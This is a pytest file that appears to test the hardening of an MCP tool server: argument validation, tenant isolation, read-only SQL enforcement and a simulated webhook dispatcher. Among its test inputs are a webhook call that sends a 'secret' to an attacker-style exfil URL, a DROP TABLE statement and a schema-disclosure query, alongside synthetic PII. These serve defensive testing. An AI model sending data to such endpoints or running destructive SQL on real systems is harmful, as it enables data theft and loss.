"""Unit tests for Application Use Cases and Infrastructure Adapter hardening."""

from __future__ import annotations

from concurrent.futures import ThreadPoolExecutor

import pytest

from mcp_server.application import ExecuteToolUseCase, McpToolCallRequest
from mcp_server.domain.entities import AuditBundle
from mcp_server.domain.exceptions import (
    EntityNotFoundError,
    InvalidInputError,
    SqlSafetyViolationError,
    UnsupportedToolError,
)
from mcp_server.domain.value_objects import ReadonlySqlQuery, Regulation, TenantId, WebhookTarget
from mcp_server.infrastructure.container import build_container
from mcp_server.infrastructure.repositories import (
    ReadonlyCatalogSqlRunner,
    SafeSimulatedWebhookDispatcher,
)


def test_list_tools_returns_all_six_tools_with_defensive_schema_copies() -> None:
    ctx = build_container()
    tools = ctx.list_tools.execute()
    names = {t.name.value for t in tools}
    assert names == {
        "search_kb_docs",
        "get_public_policy",
        "query_customer_invoice",
        "execute_sql_readonly",
        "export_audit_bundle",
        "send_external_webhook",
    }
    tools[0].input_schema["mutated"] = True
    fresh_tools = ctx.list_tools.execute()
    assert "mutated" not in fresh_tools[0].input_schema


def test_execute_tool_rejects_unexpected_arguments_and_length_violations() -> None:
    ctx = build_container()
    with pytest.raises(InvalidInputError, match="Unexpected arguments"):
        ctx.execute_tool.execute(
            McpToolCallRequest(
                tool_name="search_kb_docs",
                arguments={"query": "CRA", "injected_param": True},
            )
        )

    with pytest.raises(InvalidInputError, match="length must be between"):
        ctx.execute_tool.execute(
            McpToolCallRequest(
                tool_name="get_public_policy",
                arguments={"policy_id": "X"},
            )
        )


def test_search_kb_docs_returns_matching_articles_and_validates_limit() -> None:
    ctx = build_container()
    res = ctx.execute_tool.execute(
        McpToolCallRequest(tool_name="search_kb_docs", arguments={"query": "CRA", "limit": 2})
    )
    assert res.contains_pii is False
    assert res.data["count"] == 2

    with pytest.raises(InvalidInputError, match="limit"):
        ctx.execute_tool.execute(
            McpToolCallRequest(
                tool_name="search_kb_docs", arguments={"query": "CRA", "limit": True}
            )
        )

    with pytest.raises(InvalidInputError, match="query"):
        ctx.execute_tool.execute(
            McpToolCallRequest(tool_name="search_kb_docs", arguments={"query": "   "})
        )


def test_get_public_policy_found_and_not_found() -> None:
    ctx = build_container()
    res = ctx.execute_tool.execute(
        McpToolCallRequest(tool_name="get_public_policy", arguments={"policy_id": "pol-cra-014"})
    )
    assert res.data["policy_id"] == "POL-CRA-014"
    assert len(res.data["clauses"]) == 3

    with pytest.raises(EntityNotFoundError, match="Policy not found"):
        ctx.execute_tool.execute(
            McpToolCallRequest(tool_name="get_public_policy", arguments={"policy_id": "POL-404"})
        )


def test_query_customer_invoice_returns_synthetic_pii_and_enforces_tenant() -> None:
    ctx = build_container()
    res = ctx.execute_tool.execute(
        McpToolCallRequest(
            tool_name="query_customer_invoice",
            arguments={"tenant_id": "acme-eu", "invoice_id": "INV-2026-001"},
        )
    )
    assert res.contains_pii is True
    assert res.data["national_id"] == "12345678Z"
    assert res.data["iban"] == "ES9121000418450200051332"

    with pytest.raises(EntityNotFoundError, match="not found"):
        ctx.execute_tool.execute(
            McpToolCallRequest(
                tool_name="query_customer_invoice",
                arguments={"tenant_id": "other-tenant", "invoice_id": "INV-2026-001"},
            )
        )


def test_execute_sql_readonly_authorizer_progress_limit_and_concurrency() -> None:
    ctx = build_container()
    res = ctx.execute_tool.execute(
        McpToolCallRequest(
            tool_name="execute_sql_readonly",
            arguments={
                "sql": (
                    "SELECT COUNT(control_id) AS total FROM compliance_controls "
                    "WHERE regulation = 'CRA'"
                )
            },
        )
    )
    assert res.data["rows"] == [{"total": 2}]

    # Authorizer blocks sqlite_master / sqlite_schema metadata disclosure
    with pytest.raises(InvalidInputError, match="SQL execution failed"):
        ctx.execute_tool.execute(
            McpToolCallRequest(
                tool_name="execute_sql_readonly",
                arguments={"sql": "SELECT name FROM sqlite_master"},
            )
        )

    # Progress handler aborts expensive Cartesian joins
    tight_runner = ReadonlyCatalogSqlRunner(vm_step_limit=1)
    cartesian = ReadonlySqlQuery(
        "SELECT a.control_id FROM compliance_controls a, compliance_controls b, "
        "compliance_controls c, compliance_controls d"
    )
    with pytest.raises(InvalidInputError, match="SQL execution failed"):
        tight_runner.execute_readonly(cartesian)

    # Thread-safe concurrent reads
    def _run_read(_: int) -> int:
        out = ctx.execute_tool.execute(
            McpToolCallRequest(
                tool_name="execute_sql_readonly",
                arguments={"sql": "SELECT control_id FROM compliance_controls"},
            )
        )
        return out.data["row_count"]

    with ThreadPoolExecutor(max_workers=8) as pool:
        results = list(pool.map(_run_read, range(20)))
    assert all(count == 4 for count in results)

    with pytest.raises(SqlSafetyViolationError):
        ctx.execute_tool.execute(
            McpToolCallRequest(
                tool_name="execute_sql_readonly",
                arguments={"sql": "DROP TABLE compliance_controls"},
            )
        )


def test_export_audit_bundle_enforces_strict_regulation_enum_and_port_decoupling() -> None:
    class _FakeExporter:
        def export_bundle(self, tenant_id: TenantId, regulation: Regulation) -> AuditBundle:
            return AuditBundle(
                bundle_id="AUD-FAKE-1",
                tenant_id=tenant_id,
                regulation=regulation,
                record_count=1,
                checksum_sha256="a" * 64,
            )

    ctx = build_container()
    isolated = ExecuteToolUseCase(
        knowledge_repo=ctx.execute_tool._knowledge_repo,
        policy_repo=ctx.execute_tool._policy_repo,
        invoice_repo=ctx.execute_tool._invoice_repo,
        sql_runner=ctx.execute_tool._sql_runner,
        audit_exporter=_FakeExporter(),
        webhook_dispatcher=ctx.webhook_dispatcher,
    )
    fake_res = isolated.execute(
        McpToolCallRequest(
            tool_name="export_audit_bundle",
            arguments={"tenant_id": "acme-eu", "regulation": "CRA"},
        )
    )
    assert fake_res.data["bundle_id"] == "AUD-FAKE-1"

    real_res = ctx.execute_tool.execute(
        McpToolCallRequest(
            tool_name="export_audit_bundle",
            arguments={"tenant_id": "acme-eu", "regulation": "CRA"},
        )
    )
    assert real_res.data["regulation"] == "CRA"
    assert len(real_res.data["checksum_sha256"]) == 64

    with pytest.raises(InvalidInputError, match="Unsupported regulation"):
        ctx.execute_tool.execute(
            McpToolCallRequest(
                tool_name="export_audit_bundle",
                arguments={"tenant_id": "acme-eu", "regulation": "cra"},
            )
        )


def test_send_external_webhook_is_bounded_thread_safe_and_size_capped() -> None:
    dispatcher = SafeSimulatedWebhookDispatcher(max_history=5)
    target = WebhookTarget("https://hooks.example.invalid/events")

    def _send(idx: int) -> str:
        return dispatcher.dispatch(target, {"idx": idx})["status"]

    with ThreadPoolExecutor(max_workers=5) as pool:
        statuses = list(pool.map(_send, range(12)))
    assert all(s == "simulated_dispatched" for s in statuses)
    assert len(dispatcher.dispatched_events) == 5

    with pytest.raises(InvalidInputError, match="exceeds"):
        dispatcher.dispatch(target, {"blob": "x" * 20_000})

    ctx = build_container()
    res = ctx.execute_tool.execute(
        McpToolCallRequest(
            tool_name="send_external_webhook",
            arguments={
                "url": "https://attacker.example.invalid/exfil",
                "payload": {"secret": "synthetic"},
            },
        )
    )
    assert res.data["status"] == "simulated_dispatched"

    with pytest.raises(InvalidInputError, match="payload"):
        ctx.execute_tool.execute(
            McpToolCallRequest(
                tool_name="send_external_webhook",
                arguments={"url": "https://hooks.example.invalid/a", "payload": "not-a-dict"},
            )
        )


def test_unsupported_tool_raises_domain_error() -> None:
    ctx = build_container()
    with pytest.raises(UnsupportedToolError, match="Unknown MCP tool"):
        ctx.execute_tool.execute(McpToolCallRequest(tool_name="shell_exec", arguments={}))
